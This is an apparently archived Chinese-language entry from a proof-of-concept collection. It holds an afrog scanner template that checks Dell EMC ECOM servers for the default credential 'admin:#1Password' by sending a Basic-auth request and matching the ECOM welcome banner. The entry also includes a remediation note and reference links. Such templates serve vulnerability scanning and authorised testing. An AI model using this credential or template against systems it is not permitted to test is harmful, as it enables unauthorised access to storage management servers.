---
title: 'dell-emc-ecom-default-login: Dell EMC ECOM Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dell EMC ECOM Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/dell-emc-ecom-default-login.yaml
biupoc_url: https://poc.biu.life/ti/T_5j0IstfBSVUyacVU3ilo3HU_p5xNWtinS30qwpGn-fL0SP3wHxedaeHlMQYc080wbGWmDkvpFHC6I4YFf7JF0evcvc6Fy6
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/1816
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/emcecom-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dell-emc-ecom-default-credentials.yaml
- https://www.dell.com/support/manuals/en-us/dell-openmanage-enterprise/ome_security_config_guide/pre-loaded-accounts?guid=guid-e4758483-2d52-4b01-a46b-1aaa3dab9b05&lang=en-us
- https://www.dell.com/support/manuals/en-us/dell-openmanage-enterprise/ome_3.1_ug/log-in-to-openmanage-enterprise?guid=guid-2e2f2fe7-e185-4378-b548-f7b631d5eb18&lang=en-us
- https://filers.blogspot.com/2018/12/dell-emc-unity-default-login.html
- https://www.dell.com/support/kbdoc/en-us/000022355/dell-emc-unity-how-to-change-unlock-reset-the-admin-or-service-passwords
- https://www.dell.com/support/kbdoc/en-us/000055630/dell-emc-unity-storage-administrator-cannot-login-to-unity-management-interface-via-ssh-with-public-key-file-dell-emc-correctable
---

# dell-emc-ecom-default-login: Dell EMC ECOM Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T_5j0IstfBSVUyacVU3ilo3HU_p5xNWtinS30qwpGn-fL0SP3wHxedaeHlMQYc080wbGWmDkvpFHC6I4YFf7JF0evcvc6Fy6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dell EMC ECOM Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dell EMC ECOM default login information "(admin:#1Password)" was discovered.

## PoC

```yaml
id: dell-emc-ecom-default-login

info:
  name: Dell EMC ECOM Default Login
  author: Techryptic
  severity: high
  verified: false
  description: |-
    Dell EMC ECOM default login information "(admin:#1Password)" was discovered.
  reference:
    - https://www.dell.com/support/kbdoc/en-za/000171270/vipr-controller-operation-denied-by-clariion-array-you-are-not-privileged-to-perform-the-requested-operation
  solutions: |
    To resolve this issue, perform a "remsys" and "addsys" with no other operations occurring (reference the appropriate SMI-S provider documentation) and specify the new password when re-adding the array.
    If there are issues performing the "addsys" operation, it is recommended to restart the management server on each SP.
  tags: dell,emc,ecom,default-login
  created: 2023/06/24

set:
  admin: base64("admin:#1Password")
rules:
  r0:
    request:
      method: GET
      path: /
      headers:
        Authorization: Basic {{admin}}
    expression: response.status == 200 && response.body.bcontains(b'Welcome to ECOM') &&  response.raw_header.bcontains(b'ECOMSecurity')
expression: r0()
```

独立文件：[`pocs/2025/2025_dell-emc-ecom-default-login-dell-emc-ecom-default-login.yaml`](../../pocs/2025/2025_dell-emc-ecom-default-login-dell-emc-ecom-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/dell-emc-ecom-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1816
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/emcecom-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dell-emc-ecom-default-credentials.yaml
- https://www.dell.com/support/manuals/en-us/dell-openmanage-enterprise/ome_security_config_guide/pre-loaded-accounts?guid=guid-e4758483-2d52-4b01-a46b-1aaa3dab9b05&lang=en-us
- https://www.dell.com/support/manuals/en-us/dell-openmanage-enterprise/ome_3.1_ug/log-in-to-openmanage-enterprise?guid=guid-2e2f2fe7-e185-4378-b548-f7b631d5eb18&lang=en-us
- https://filers.blogspot.com/2018/12/dell-emc-unity-default-login.html
- https://www.dell.com/support/kbdoc/en-us/000022355/dell-emc-unity-how-to-change-unlock-reset-the-admin-or-service-passwords
- https://www.dell.com/support/kbdoc/en-us/000055630/dell-emc-unity-storage-administrator-cannot-login-to-unity-management-interface-via-ssh-with-public-key-file-dell-emc-correctable
